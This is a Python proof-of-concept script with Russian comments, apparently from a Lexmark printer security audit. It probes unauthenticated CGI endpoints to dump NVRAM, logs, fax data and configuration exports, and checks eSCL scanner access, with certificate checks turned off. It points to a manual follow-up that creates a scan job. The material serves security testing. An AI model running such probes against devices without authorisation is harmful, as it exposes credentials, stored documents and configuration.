"""04: HTTP/eSCL — анонимный доступ к CGI-диагностике и сканированию (08 § 2.2–2.3).

Проверяем, отдают ли эндпоинты данные БЕЗ входа в EWS:
/cgi-bin/nvram (дамп NVRAM), /cgi-bin/tarlogs (tar.gz логов + /var/faxdata),
экспорт конфигурации UCF, /eSCL/ScannerCapabilities на нескольких портах.
Скрипт только читает; задание сканирования не создаёт.
"""
import ssl
import sys
import urllib.error
import urllib.request

sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent))
from poc_common import log, preview, run_dir, save, target

PATHS = [
    "/", "/se_index.html",
    "/cgi-bin/nvram", "/cgi-bin/tarlogs", "/cgi-bin/authLog", "/cgi-bin/security_logs",
    "/cgi-bin/exportfile/printer/config/secure/settings.ucf",
    "/cgi-bin/dynamic/printing/printeract.html",
]
ESCL_PORTS = [80, 443, 7670, 8080, 8899]


def fetch(url, timeout=8.0, method="GET"):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, method=method,
                                 headers={"User-Agent": "lexmark-audit-poc/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers or {}), e.read() if hasattr(e, "read") else b""
    except OSError as e:
        return None, {}, str(e).encode()


def main():
    ip = target()
    out = run_dir("http_escl")
    for path in PATHS:
        for scheme, port in (("http", 80), ("https", 443)):
            url = f"{scheme}://{ip}:{port}{path}"
            status, headers, body = fetch(url)
            name = f"{scheme}_{path.strip('/').replace('/', '_') or 'root'}"
            if status is None:
                continue
            size = len(body)
            log(f"[{status}] {url} ({size} байт)")
            if status == 200 and size:
                save(out, f"200_{name}.bin", body)
                log(f"    >> {preview(body)!r}")
            elif status:
                save(out, f"{status}_{name}.txt", body if size < 100000 else body[:100000])
            break  # второй схема-порт пробуем только если первый вообще не отвечал

    log("[i] eSCL: GET ScannerCapabilities (изменений не вносит)")
    for port in ESCL_PORTS:
        scheme = "https" if port in (443, 8443) else "http"
        url = f"{scheme}://{ip}:{port}/eSCL/ScannerCapabilities"
        status, _, body = fetch(url, timeout=5.0)
        if status is None:
            continue
        log(f"[{status}] {url} ({len(body)} байт)")
        if status == 200:
            save(out, f"escl_caps_{port}.xml", body)
            log("[!] eSCL ОТДАЛ capabilities БЕЗ аутентификации — анонимное сканирование доступно")
            log("    следующий шаг вручную: POST CreateScanJob по инструкции из отчёта 08 § 2.2")
            break
    log(f"[✓] артефакты: {out}")


if __name__ == "__main__":
    main()
